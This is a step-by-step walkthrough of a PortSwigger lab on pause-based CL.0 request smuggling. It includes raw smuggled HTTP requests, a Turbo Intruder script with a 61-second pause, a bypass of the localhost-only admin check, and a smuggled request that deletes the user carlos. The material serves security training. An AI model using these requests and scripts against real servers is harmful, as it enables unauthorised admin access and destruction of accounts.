# [Server-side pause-based request smuggling](https://portswigger.net/web-security/request-smuggling/browser/pause-based-desync/lab-server-side-pause-based-request-smuggling)

**Goal:** reach the admin panel at `/admin` and delete the user **carlos**.

**Type of bug:** pause-based **CL.0** desync.

**Tool needed:** Turbo Intruder (Burp's core tools are not enough here).

---

## 1. The idea in plain words

- The **front-end** server passes your request on to the **back-end** server.
- On some pages, the back-end sends a reply **as soon as it sees the headers**.
- It replies with a **redirect**… but it does **not** close the connection.
- So anything you send **after a pause** is read as a **brand new request**.
- That second request is the one you **smuggle** in. You aim it at `/admin`.

**CL.0** = the back-end ignores the `Content-Length` and treats the body as its own request.

**Pause-based** = you rely on **timing** (a pause) instead of a normal body.

---

## 2. How the servers are set up

```mermaid
flowchart LR
    A["You / Burp"] -->|"HTTPS request"| B["Front-end server"]
    B -->|"streams request"| C["Back-end server"]
    C -->|"/admin = localhost only"| D[("Admin panel")]
```

The admin panel **only trusts local users**.

That is why you later set the **Host** to `localhost`.

---

## 3. The attack, step by step as a picture

```mermaid
sequenceDiagram
    participant Y as "You (Turbo Intruder)"
    participant F as "Front-end"
    participant B as "Back-end"
    Y->>F: POST /resources (headers only)
    F->>B: stream the headers
    Note over B: Redirect page.<br/>Sends 301, keeps connection open.
    Note over Y,B: PAUSE 61 seconds
    Y->>F: send the body (the smuggled request)
    F->>B: stream the body
    Note over B: Reads the body as a NEW request
    B-->>Y: Reply to the smuggled /admin request
```

---

## 4. The full route from start to solved

```mermaid
flowchart TD
    S1["See Apache 2.4.52 in the Server header"] --> S2["Find a redirect: GET /resources goes to /resources/"]
    S2 --> S3["Right-click, send to Turbo Intruder"]
    S3 --> S4["Change to POST, set Connection: keep-alive"]
    S4 --> S5["Put a GET /admin/ request in the body"]
    S5 --> S6["Pause 61s at end of headers, queue twice"]
    S6 --> S7{"Second reply = admin panel?"}
    S7 -->|"Yes, local only"| S8["Change smuggled Host to localhost"]
    S8 --> S9["Read delete form: action, username, csrf"]
    S9 --> S10["Build POST /admin/delete in the body"]
    S10 --> S11["Fix pauseMarker so it pauses once"]
    S11 --> S12["Launch, carlos deleted, lab solved"]
```

---

## 5. Find the desync (confirm the bug)

**Step 1.** In Burp, look at the **Server** header. It says **Apache 2.4.52**.
This version can be hit by pause-based CL.0 on **redirect** pages.

**Step 2.** In Repeater, send a folder path with **no trailing slash**:

```http
GET /resources HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
```

You get a **redirect** to `/resources/`. Good, that is your vector.

**Step 3.** Right-click the request -> **Extensions > Turbo Intruder > Send to Turbo Intruder**.

**Step 4.** In Turbo Intruder:

- Right-click -> **Change request method** -> make it a **POST**.
- Set `Connection: keep-alive`.
- Put a full **GET /admin/** request in the **body**.

Your request should look like this:

```http
POST /resources HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Cookie: session=YOUR-SESSION-COOKIE
Connection: keep-alive
Content-Type: application/x-www-form-urlencoded
Content-Length: CORRECT

GET /admin/ HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
```

**Step 5.** Paste this script. It sends the request **twice** and **pauses 61 seconds** after the blank line that ends the headers:

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           requestsPerConnection=500,
                           pipeline=False
                           )

    engine.queue(target.req, pauseMarker=['\r\n\r\n'], pauseTime=61000)
    engine.queue(target.req)

def handleResponse(req, interesting):
    table.add(req)
```

**Step 6.** Launch. Nothing happens for 61 seconds. Then you see **two rows**:

- Row 1 = the `/resources` redirect (normal).
- Row 2 = a reply to **GET /admin/**.

Row 2 says the admin panel is **local users only**.
That blank-wait-then-reply **proves the bug**.

---

## 6. Exploit it

**Step 7.** Go back to the request. In the **smuggled** request, change:

```
Host: localhost
```

Relaunch. After 61 seconds you **reach the admin panel**.

**Step 8.** Read the response. Find the delete form and note **three things**:

- The form **action**: `/admin/delete`
- The input **name**: `username`
- The **csrf** token

**Step 9.** Build the delete request in the body:

```http
POST /resources HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Cookie: session=YOUR-SESSION-COOKIE
Connection: keep-alive
Content-Type: application/x-www-form-urlencoded
Content-Length: CORRECT

POST /admin/delete/ HTTP/1.1
Host: localhost
Content-Type: x-www-form-urlencoded
Content-Length: CORRECT

csrf=YOUR-CSRF-TOKEN&username=carlos
```

---

## 7. The one tricky part: pause only **once**

Your request now has **two** blank lines (`\r\n\r\n`):

1. after the **outer** headers,
2. after the **inner** headers.

The default `pauseMarker=['\r\n\r\n']` would pause at **both** = two long waits = broken.

**Fix:** give it a marker that appears **once**, so there is **one** pause.

```python
pauseMarker=['Content-Length: CORRECT\r\n\r\n']
```

> **Note:** PortSwigger's text matches the **outer** `Content-Length` line.
> In your screenshot you used `Content-Length: 53\r\n\r\n` (the **inner** one) and it still solved the lab.
> Both are fine, the rule that matters is **only one pause point**.

**Step 10.** Launch. After 61 seconds, **carlos is deleted** and the **lab is solved**.
